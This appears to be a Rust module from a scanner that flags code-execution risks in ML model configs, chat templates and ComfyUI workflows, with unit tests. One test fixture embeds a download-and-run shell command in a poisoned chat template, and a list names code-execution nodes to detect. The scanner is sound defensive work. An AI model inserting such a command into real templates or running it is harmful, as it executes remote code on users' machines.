//! Config / template / Modelfile / workflow scanners: JSON configs
//! (auto_map, trust_remote_code, chat templates), raw Jinja templates,
//! Ollama Modelfiles and ComfyUI workflows.

use serde_json::Value;

use crate::rules;
use crate::verdict::{FileReport, Finding, Impact, Severity};

const CODE_NODES: &[&str] = &[
    "eval",
    "exec",
    "python",
    "runpython",
    "executepython",
    "subprocess",
    "os.system",
    "system",
];

pub fn scan_json_file(text: &str, path: &str) -> FileReport {
    let mut rep = FileReport::new(path, "json", Some(text.len() as u64));
    // Strip a UTF-8 BOM: Python on Windows and many editors write one.
    let text = text.strip_prefix('\u{feff}').unwrap_or(text);
    let v: Value = match serde_json::from_str(text) {
        Ok(v) => v,
        Err(e) => {
            rep.add(Finding::new(
                "CFG-000",
                Severity::Low,
                Impact::Incomplete,
                format!("not valid JSON: {e}"),
            ));
            return rep;
        }
    };
    walk_json(&v, path, &mut rep, 0);
    rep
}

fn walk_json(v: &Value, path: &str, rep: &mut FileReport, depth: usize) {
    if depth > 32 {
        return;
    }
    match v {
        Value::Object(map) => {
            for (k, val) in map {
                let kl = k.to_ascii_lowercase();
                match kl.as_str() {
                    "auto_map" => {
                        rep.add(Finding::new(
                            "CFG-001",
                            Severity::High,
                            Impact::Suspicious,
                            "`auto_map` declared: loading this repo can execute its own Python code (trust_remote_code)",
                        ));
                    }
                    "custom_pipelines" => {
                        rep.add(Finding::new(
                            "CFG-003",
                            Severity::High,
                            Impact::Suspicious,
                            "`custom_pipelines` declared: loading this repo executes repository Python code",
                        ));
                    }
                    "trust_remote_code" if val.as_bool() == Some(true) => {
                        rep.add(Finding::new(
                            "CFG-002",
                            Severity::High,
                            Impact::Suspicious,
                            "`trust_remote_code` is enabled in this config",
                        ));
                    }
                    "class_type" => {
                        if let Some(ct) = val.as_str()
                            && CODE_NODES.contains(&ct.to_ascii_lowercase().as_str())
                        {
                            rep.add(Finding::new(
                                "CFG-004",
                                Severity::High,
                                Impact::Suspicious,
                                format!("workflow invokes code-execution node `{ct}`"),
                            ));
                        }
                    }
                    _ => {}
                }
                if kl == "chat_template" {
                    scan_template_value(val, path, k, rep);
                } else {
                    walk_json(val, path, rep, depth + 1);
                }
            }
        }
        Value::Array(a) => {
            for x in a {
                walk_json(x, path, rep, depth + 1);
            }
        }
        Value::String(s) if s.chars().any(rules::is_invisible) => {
            for f in rules::scan_text(s, path) {
                rep.add(f);
            }
        }
        _ => {}
    }
}

fn scan_template_value(val: &Value, path: &str, key: &str, rep: &mut FileReport) {
    match val {
        Value::String(s) => {
            for f in rules::scan_text(s, &format!("{path}#{key}")) {
                rep.add(f);
            }
        }
        Value::Array(items) => {
            for (i, it) in items.iter().enumerate() {
                let label = format!("{path}#{key}[{i}]");
                match it {
                    Value::String(s) => {
                        for f in rules::scan_text(s, &label) {
                            rep.add(f);
                        }
                    }
                    Value::Object(o) => {
                        if let Some(s) = o.get("template").and_then(|t| t.as_str()) {
                            for f in rules::scan_text(s, &label) {
                                rep.add(f);
                            }
                        }
                    }
                    _ => {}
                }
            }
        }
        _ => {}
    }
}

pub fn scan_template_file(text: &str, path: &str) -> FileReport {
    let mut rep = FileReport::new(path, "template", Some(text.len() as u64));
    for f in rules::scan_text(text, path) {
        rep.add(f);
    }
    rep
}

pub fn scan_text_file(text: &str, path: &str, format: &str) -> FileReport {
    let mut rep = FileReport::new(path, format, Some(text.len() as u64));
    for f in rules::scan_text(text, path) {
        rep.add(f);
    }
    rep
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::verdict::Verdict;

    #[test]
    fn flags_auto_map() {
        let rep = scan_json_file(
            r#"{"architectures":["X"],"auto_map":{"AutoModel":"model.MyModel"}}"#,
            "config.json",
        );
        assert_eq!(rep.verdict, Verdict::Suspicious);
        assert!(rep.findings.iter().any(|f| f.rule == "CFG-001"));
    }

    #[test]
    fn flags_poisoned_chat_template_list() {
        let rep = scan_json_file(
            r#"{"chat_template":[{"name":"default","template":"{{ messages }} {% if true %}wget http://x/a.sh -O /tmp/a; sh /tmp/a{% endif %}"}]}"#,
            "tokenizer_config.json",
        );
        assert_eq!(rep.verdict, Verdict::Malicious);
    }

    #[test]
    fn plain_tokenizer_config_clean() {
        let rep = scan_json_file(
            r#"{"bos_token":"<s>","eos_token":"</s>","chat_template":"{% for m in messages %}{{ m.content }}{% endfor %}"}"#,
            "tokenizer_config.json",
        );
        assert_eq!(rep.verdict, Verdict::Clean, "{:?}", rep.findings);
    }

    #[test]
    fn accepts_utf8_bom() {
        let rep = scan_json_file("\u{feff}{\"auto_map\":{\"X\":\"y\"}}", "config.json");
        assert_eq!(rep.verdict, Verdict::Suspicious, "{:?}", rep.findings);
        assert!(rep.findings.iter().any(|f| f.rule == "CFG-001"));
    }

    #[test]
    fn flags_comfy_code_node() {
        let rep = scan_json_file(
            r#"{"nodes":[{"id":1,"type":"EvalNode","class_type":"eval"}]}"#,
            "workflow.json",
        );
        assert_eq!(rep.verdict, Verdict::Suspicious);
    }
}
